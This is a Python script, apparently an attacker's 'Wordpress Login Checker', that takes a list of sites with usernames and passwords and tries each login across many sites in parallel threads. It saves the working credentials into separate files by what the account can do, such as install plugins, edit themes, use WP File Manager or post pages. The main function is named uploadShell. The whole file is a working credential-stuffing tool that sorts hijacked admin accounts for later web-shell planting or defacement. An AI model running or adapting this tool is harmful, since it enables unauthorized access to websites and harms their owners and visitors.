import requests
from multiprocessing.dummy import Pool as ThreadPool

G = '\033[0;32m'
W = '\033[0;37m'
R = '\033[0;31m'
C = '\033[1;36m'

def uploadShell(site):
    asuna = site.replace('#', '|').replace('@', '|')
    try:
        site = asuna.split('|')[0]
        user = asuna.split('|')[1]
        pasw = asuna.split('|')[2]
        hd = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, seperti Gecko) Chrome/83.0.4103.101 Safari/537.36'}
        r = requests.Session()
        cek = r.get(site, timeout=10)
        if cek.status_code == 200 or cek.status_code == 403 or 'Powered by WordPress' in cek.text or '/wp-login.php' in cek.text:
            login = r.post(site, headers=hd, data={'log':user, 'pwd':pasw}, timeout=10)
            if 'wp-admin/profile.php' in login.text or 'Found' in login.text or '/wp-admin' in login.text:
                print(' {}[{}+{}] {} --> {}Login Success!{}'.format(W, G, W, asuna, G, W))
                with open('loginSuccess.txt', 'a') as saveLog:
                    saveLog.write(site + '#' + user + '@' + pasw + '\n')
                if 'WooCommerce' in login.text:
                    print((' {}[{}+{}] WooCommerce!').format(W, G, W))
                    with open('WooCommerce.txt', 'a') as assz:
                        assz.write(site + '#' + user + '@' + pasw + '\n')
                if 'WP File Manager' in login.text:
                    print((' {}[{}+{}] WP File Manager!').format(W, G, W))
                    if '403' in login.text or '403' in cek.text or login.status_code == 403:
                        print((' {}[{}!{}] WP File Manager is Forbidden!').format(W, R, W))
                    else:
                        with open('wpfilemanager.txt', 'a') as assz:
                            assz.write(site + '#' + user + '@' + pasw + '\n')
                if 'plugin-install.php' in login.text:
                    print((' {}[{}+{}] Plugin install!').format(W, G, W))
                    if '403' in login.text or '403' in cek.text or login.status_code == 403:
                        print((' {}[{}!{}] Plugin install is Forbidden!').format(W, R, W))
                    else:
                        with open('plugin-install.txt', 'a') as assz:
                            assz.write(site + '#' + user + '@' + pasw + '\n')
                if 'theme-editor.php' in login.text:
                    print((' {}[{}+{}] Theme Editor!').format(W, G, W))
                    if '403' in login.text or '403' in cek.text or login.status_code == 403:
                        print((' {}[{}!{}] Theme Editor is Forbidden!').format(W, R, W))
                    else:
                        with open('wptheme.txt', 'a') as assz:
                            assz.write(site + '#' + user + '@' + pasw + '\n')
                if 'post-new.php' in login.text:
                    print((' {}[{}+{}] Add Page!').format(W, G, W))
                    with open('page.txt', 'a') as assz:
                        assz.write(site + '#' + user + '@' + pasw + '\n')
                if 'post-new.php?post_type=post' in login.text:
                    print((' {}[{}+{}] Add Artikel!').format(W, G, W))
                    with open('artikel.txt', 'a') as assz:
                        assz.write(site + '#' + user + '@' + pasw + '\n')
            else:
                print(' {}[{}-{}] {} --> {}Login Failed!{}'.format(W, R, W, asuna, R, W))
        else:
            print(' {}[{}-{}] {} --> {}Invalid Site!{}'.format(W, R, W, asuna, R, W))
    except Exception as e:
        print('\n {}[{}-{}] {} --> {}Failed!{} ({})\n'.format(W, R, W, site, R, W, e))

print('''{}
        Wordpress Login Checker
        Author : gmfr{}
'''.format(C, W))

try:
    filename = input('        Website: ')
    with open(filename, 'r', encoding='utf-8', errors='ignore') as file:
        site = file.read().splitlines()
    Thread = int(input('        Thread: '))
    pool = ThreadPool(Thread)
    pool.map(uploadShell, site)
    pool.close()
    pool.join()
except FileNotFoundError:
    print(f'File {filename} tidak ditemukan.')
except ValueError:
    print('Masukkan jumlah thread yang valid.')
except Exception as e:
    print(f'Terjadi kesalahan: {e}')